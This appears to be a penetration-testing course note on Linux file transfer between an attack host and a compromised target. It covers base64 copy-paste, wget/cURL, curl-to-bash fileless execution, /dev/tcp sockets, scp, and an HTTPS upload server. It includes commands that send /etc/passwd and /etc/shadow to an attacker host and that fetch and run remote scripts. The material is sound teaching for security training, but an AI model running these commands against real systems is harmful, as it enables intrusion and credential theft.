
# Section 3: Linux File Transfer Methods (Theory & Commands)

## 1. Overview
Linux systems offer multiple built-in utilities for transferring files across networks or directly through terminal sessions. While Linux supports protocols like FTP and SMB, most real-world attackers and red teamers rely on **HTTP and HTTPS** because outbound web traffic is commonly allowed through firewalls.

---

## 2. Download Methods (Attack Host to Target Linux)

### A. Base64 Encoding & Decoding (Offline / Terminal Copy-Paste)
* **Concept:** Converts any binary or text file into a single-line Base64 string that can be copied and pasted directly into a terminal without opening a network connection. Always verify file integrity with `md5sum` before and after transfer.
* **Best Use Case:** Small files (such as SSH private keys `id_rsa`) when network ports are restricted.

**Step 1 — Attack Host (Check Hash & Encode File to One Line):**
~~~bash
md5sum id_rsa
cat id_rsa |base64 -w 0;echo
~~~

**Step 2 — Target Linux (Decode String & Verify Hash):**
~~~bash
echo -n 'LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0...' | base64 -d > id_rsa
md5sum id_rsa
~~~

---

### B. Web Downloads (`wget` and `cURL`)
* **Concept:** Standard HTTP/HTTPS command-line clients pre-installed on most Linux distributions. `wget` uses uppercase `-O` for the output path, while `cURL` uses lowercase `-o`.

**Target Linux (Download via `wget`):**
~~~bash
wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -O /tmp/LinEnum.sh
~~~

**Target Linux (Download via `cURL`):**
~~~bash
curl -o /tmp/LinEnum.sh https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
~~~

---

### C. Fileless Execution (In-Memory via Pipes)
* **Concept:** Uses Linux pipes (`|`) to pass downloaded script content directly into an interpreter (`bash` or `python3`) without saving the script to disk. This reduces host-based detection (note: payloads using `mkfifo` may still create temporary files).

**Target Linux (`cURL` to `bash`):**
~~~bash
curl https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh | bash
~~~

**Target Linux (`wget` to `python3`):**
~~~bash
wget -qO- https://raw.githubusercontent.com/juliourena/plaintext/master/Scripts/helloworld.py | python3
~~~

---

### D. Bash `/dev/tcp` (Built-in Network Redirection)
* **Concept:** When `wget`, `curl`, and Python are unavailable, Bash (v2.04+ compiled with `--enable-net-redirections`) can open a raw TCP socket using `/dev/tcp` to send a manual HTTP `GET` request.

**Target Linux (Open Socket, Request File & Print Response):**
~~~bash
exec 3<>/dev/tcp/10.10.10.32/80
echo -e "GET /LinEnum.sh HTTP/1.1\n\n">&3
cat <&3
~~~

---

### E. SSH / SCP Downloads
* **Concept:** Uses Secure Copy Protocol (`scp`) over SSH (`TCP/22`) to pull files securely from an attack host. Create a temporary low-privilege user on your attack host instead of exposing your primary credentials.

**Attack Host (Enable & Start SSH Service):**
~~~bash
sudo systemctl enable ssh
sudo systemctl start ssh
netstat -lnpt
~~~

**Target Linux (Download File via `scp`):**
~~~bash
scp plaintext@192.168.49.128:/root/myroot.txt .
~~~

---

## 3. Upload Methods (Target Linux to Attack Host)

### A. HTTPS Web Upload (`uploadserver` + `cURL`)
* **Concept:** Python's `uploadserver` module adds an `/upload` HTTP POST endpoint. Pairing it with a self-signed SSL certificate (`openssl`) encrypts sensitive loot files in transit. Use `--insecure` in `cURL` to accept the self-signed certificate.

**Step 1 — Attack Host (Install `uploadserver`, Create Certificate & Start HTTPS Server):**
~~~bash
sudo python3 -m pip install --user uploadserver
openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'
mkdir https && cd https
sudo python3 -m uploadserver 443 --server-certificate ~/server.pem
~~~

**Step 2 — Target Linux (Upload Multiple Files via `cURL`):**
~~~bash
curl -X POST https://192.168.49.128/upload -F 'files=@/etc/passwd' -F 'files=@/etc/shadow' --insecure
~~~

---

### B. Hosting a Temporary Web Server on the Target
* **Concept:** Start a lightweight HTTP server directly on the compromised Linux machine and pull files from your attack host using `wget` (only works if inbound traffic to that port is not blocked by a firewall).

**Target Linux (Choose Any Available Language):**
~~~bash
# Python 3
python3 -m http.server

# Python 2.7
python2.7 -m SimpleHTTPServer

# PHP
php -S 0.0.0.0:8000

# Ruby
ruby -run -ehttpd . -p8000
~~~

**Attack Host (Pull File from Target):**
~~~bash
wget 192.168.49.128:8000/filetotransfer.txt
~~~

---

### C. SCP Upload
* **Concept:** Pushes files from the compromised target to your SSH server over `TCP/22` using standard `cp`-like syntax.

**Target Linux (Upload File via `scp`):**
~~~bash
scp /etc/passwd htb-student@10.129.86.90:/home/htb-student/
~~~
